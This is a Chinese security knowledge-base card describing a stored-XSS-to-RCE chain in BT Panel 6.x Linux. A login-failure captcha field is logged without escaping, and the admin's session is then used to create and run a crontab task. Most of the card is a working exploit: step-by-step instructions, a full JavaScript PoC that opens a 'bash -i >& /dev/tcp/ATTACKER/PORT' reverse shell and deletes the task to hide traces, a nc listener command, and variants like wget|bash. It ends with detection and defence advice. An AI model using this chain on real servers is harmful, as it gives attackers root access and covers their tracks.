---
id: web-generic-xss-bt-panel-login-failure-log-stored-csrf-crontab-toshell-rce
title: 宝塔面板 6.x Linux 登录失败日志存储型 XSS 借管理员会话 CSRF 调 crontab toShell 计划任务反弹 shell
type: scenario
domain: web
path: web/generic/xss
technique: bt-panel-login-log-stored-xss-csrf-crontab-toshell-rce
affected_versions: 宝塔面板 Linux 6.x（原文标注“6.x linux版本”记录验证码错误并入库；5.x 无此行为；官方已修复）
tags:
- web
- xss
- stored-xss
- csrf
- panel
- baota
- bt-panel
- crontab
- cron
- rce
- login-log
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1403
  verified_at: '2026-12-20T02:43:08+08:00'
  notes: 已对照原文核对：6.x 登录失败记录验证码 code 经 class/public.py 写日志无过滤、后台安全模块展示触发、addTask/execTask/delTask 的 /crontab AddCrontab(type=minute-n,sType=toShell,sBody 编码 bash -i /dev/tcp)/GetCrontab/StartTask/DelCrontab 链路与原文 JS PoC 一致；affected_versions 与原文“6.x linux版本、相对5.x、官方已修复”一致。原文图片为外链（当前不可达），技术内容均来自正文文字与代码。未实际复现。
url: /docs/web/generic/xss/web-generic-xss-bt-panel-login-failure-log-stored-csrf-crontab-toshell-rce/
draft: false
kb_aliases:
- 宝塔面板 存储型 XSS
- 宝塔 6.x 登录日志 XSS
- BT Panel 存储 XSS + CSRF
- 登录失败日志 XSS
- 验证码 code 字段 存储 XSS
- crontab toShell 反弹 shell
- AddCrontab CSRF getshell
- StartTask 计划任务 提权
- 安全模块 登录日志 XSS
---

## 一句话结论

宝塔面板 6.x（Linux）的登录失败处理会把 POST 的验证码 `code`（以及错误次数大于 1 时记录的用户名、密码）经 `class/public.py` 的写日志函数原样写入日志库，后台“安全模块”的登录日志页展示时未做 HTML 过滤 → 攻击者在前台登录处提交 `code=<script>...</script>` 形成存储型 XSS；管理员登录后台查看安全模块时脚本在其浏览器执行，脚本同源携带管理员会话，用 XHR POST `/crontab?action=AddCrontab`（`sType=toShell`、`sBody=<URL 编码的反弹 shell 命令>`）创建计划任务，再经 `GetCrontab` 取 id → `StartTask` 立即执行 → `DelCrontab` 删除，管理员打开后台即完成反弹 shell（getshell）。

## 原理

- **注入点（登录失败日志）**：6.x 相对 5.x 新增“记录验证码错误并存入数据库”。登录 POST 处理先判断用户名密码、再判断验证码；查询该 IP 是否有登录失败记录（错误次数大于 1 时记录用户名与密码），随后把 POST 请求里的验证码 `code` 传给写日志函数——`public.py` 中该函数只定义 `teyp` 与 `args`，把 `code` 直接写入日志，未做任何过滤/转义。
- **存储与触发**：日志存入面板的日志库（数据库），后台“安全模块”的登录日志页读取并展示；页面把内容直接输出到 HTML，未做实体转义，`<script>` 会在管理员浏览器执行。攻击者无需管理员在线，先提交 payload，管理员下次查看时触发（存储型 XSS / 日志注入）。
- **为什么能 getshell（借管理员会话做 CSRF）**：XSS 在面板后台同源执行，自动携带管理员会话 Cookie；脚本用 `XMLHttpRequest` 以 `application/x-www-form-urlencoded` POST 面板自带的计划任务接口，服务端只校验“已登录管理员”，无法区分是管理员本人还是其页面里的脚本。面板服务端以 root 运行并管理服务器，计划任务功能就是合法的命令执行面。
- **计划任务接口链**：`/crontab?action=AddCrontab` 接受 `name`、`type=minute-n`、`where1=<每 N 分钟>`、`sType=toShell`、`sBody=<脚本内容>` 等参数创建一条 shell 类型任务；`/crontab?action=GetCrontab` 返回 JSON 任务列表（含 `id`）；`/crontab?action=StartTask` 传 `id` 立即执行该任务；`/crontab?action=DelCrontab` 传 `id` 删除任务清理痕迹。`sBody` 为 URL 编码的 `bash -i >& /dev/tcp/ATTACKER/PORT 0>&1`，执行即反弹 shell。
- **为什么 CSRF 防护在此无效**：同源 XSS 可以读取页面里的任何 token 再随请求提交；本文 PoC 的接口调用甚至不需要额外 token，仅凭管理员会话即可。
- **面类产品的共性**：登录失败日志、操作日志、审计日志常记录用户名/UA/验证码等输入且展示时不做输出编码；后台的计划任务、文件管理、数据库管理、终端等功能一旦被同源脚本调用就是命令执行。

## 触发条件

- 目标是未修复的宝塔面板 6.x Linux（5.x 不记录验证码错误；官方后续已修复），登录页可被攻击者访问（公网暴露）；
- 登录失败流程要求验证码（6.x 行为），且失败记录会写入日志并在后台“安全模块”登录日志页展示；
- 管理员会登录后台并打开会展示登录日志的安全模块页面（存储型 XSS 靠管理员查看触发）；
- 计划任务功能可用，`/crontab?action=AddCrontab` 的 `sType=toShell` 任务可创建并可 `StartTask`；面板以 root 运行、目标可执行 bash（`/dev/tcp`）且能连回攻击端。

## 利用步骤

1. 访问面板登录页，随便输入账号密码提交失败，触发验证码输入框（6.x 登录失败后出现）。
2. 抓登录 POST 包，把验证码字段 `code` 改成 `<script>alert('...')</script>` 提交（用户名/密码字段在错误次数 >1 时同样入库，也可作为投点）。
3. 等管理员登录后台并打开“安全模块”的登录日志页，页面弹出 alert 即确认存储型 XSS 生效。
4. 把 payload 换成完整 JS（见 PoC）：先 `addTask(TaskName, '5', ...)` 创建 `sType=toShell` 的分钟级任务，`sBody` 为 `encodeURIComponent('bash -i >& /dev/tcp/ATTACKER/PORT 0>&1')`；`execTask(TaskName)` 里 `GetCrontab` 拿 id → `StartTask` 立即执行 → `DelCrontab` 删除。
5. 攻击机先 `nc -lvnp PORT` 监听；管理员再次打开安全模块时 XSS 发起同源请求，计划任务执行 `bash -i` 反连，监听端拿到 shell。

## PoC

```javascript
/* 存入登录日志的 XSS payload（code 字段）：
   <script>alert('xss')</script>
   验证后可替换为下面的完整利用脚本 */

function addTask(TaskName, execTime) {
    var execShell = 'bash -i >& /dev/tcp/ATTACKER/PORT 0>&1';
    execShell = encodeURIComponent(execShell);
    var params = 'name=' + TaskName + '&type=minute-n&where1=' + execTime +
                 '&hour=&minute=&week=&sType=toShell&sBody=' + execShell +
                 '&sName=&backupTo=localhost&save=&urladdress=undefined';
    var xhr = new XMLHttpRequest();
    xhr.open('POST', '/crontab?action=AddCrontab', false);   // 同步，确保先建好任务
    xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    xhr.send(params);
}

function execTask(TaskName) {
    var xhr = new XMLHttpRequest();
    xhr.open('POST', '/crontab?action=GetCrontab', true);    // 取任务列表 JSON（含 id）
    xhr.send();
    xhr.onload = function () {
        if (this.readyState == 4 && this.status == 200) {
            var res = JSON.parse(this.responseText);
            if (res[0].name == TaskName) {
                var TaskID = res[0].id.toString();
                var xhr2 = new XMLHttpRequest();
                xhr2.open('POST', '/crontab?action=StartTask', false);  // 立即执行任务
                xhr2.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
                xhr2.send('id=' + TaskID);
                delTask(res[0].id);                                   // 删除任务清理痕迹
            }
        }
    };
}

function delTask(TaskID) {
    var xhr = new XMLHttpRequest();
    xhr.open('POST', '/crontab?action=DelCrontab', false);
    xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    xhr.send('id=' + TaskID.toString());
}

var TaskName = Math.random().toString(36).substring(7);
addTask(TaskName, '5');     // type=minute-n, where1=5
execTask(TaskName);
```

```text
攻击端: nc -lvnp PORT
管理员打开后台安全模块 -> 登录日志页渲染 XSS -> 同源 XHR 建任务并 StartTask -> bash 反连 -> root shell
```

## 变体与关联

- [[web-generic-xss-phpstudy-panel-login-name-csrf-scheduled-task-rce]]：同类“面板登录处存储 XSS → 管理员会话 CSRF 计划任务 → RCE”（phpStudy Windows 面板登录名 XSS，原文仅给步骤骨架），与本卡产品、注入字段（登录失败验证码 code vs 登录名回显）、接口（/crontab toShell vs 面板计划任务）和平台均不同。
- [[web-generic-xss-admin-session-csrf-file-upload-edit-rce]]：后台存储 XSS 借管理员会话 CSRF 写文件/改入口 getshell 的通用链（Textpattern/Evolution CMS）。
- 变体：`sBody` 换成写 webshell 的脚本、`wget|bash` 下载执行、`chmod`/改 authorized_keys 等；`type=minute-n`/`where1` 可换成其它调度类型；不同面板的登录失败日志、操作日志、安全日志、审计日志里记录的用户名/UA/验证码、IP 头（XFF）等未过滤字段都可能成为同类投点；目标是其它管理后台（宝塔、phpStudy 等）时把接口换成其计划任务/文件管理/数据库管理/终端接口。
- 边界：管理员从不登录/不打开安全模块则该 XSS 不触发；面板官方修复后 code 被过滤或日志输出被转义，链断；接口有一次性 CSRF token 时需在同源脚本里先读 token 再提交（XSS 可读）；面板仅内网访问、限制来源 IP 会降低可利用性；无出网时可写文件到 Web 目录或改站点文件。

## 检测与防御

- 检测：面板日志库/登录日志出现 `<script`、`onerror=`、`fetch(`、`XMLHttpRequest` 等 HTML/JS 特征；登录 POST 的 `code` 字段含标签；管理员会话短时间 POST `/crontab?action=AddCrontab` 且 `sBody` 含 `bash`、`/dev/tcp`、`curl`、`wget` 等特征，随后 `StartTask`、`DelCrontab`；主机异常外连与计划任务临时变更。
- 防御：日志展示做上下文输出编码（HTML 实体转义）而不是信任历史数据；登录失败输入字段做长度限制与字符白名单/剥标签；计划任务等敏感接口校验 CSRF token 并绑定会话/来源、敏感操作二次认证；面板不暴露公网或限制来源 IP；及时升级面板版本；面板服务尽量降权运行。
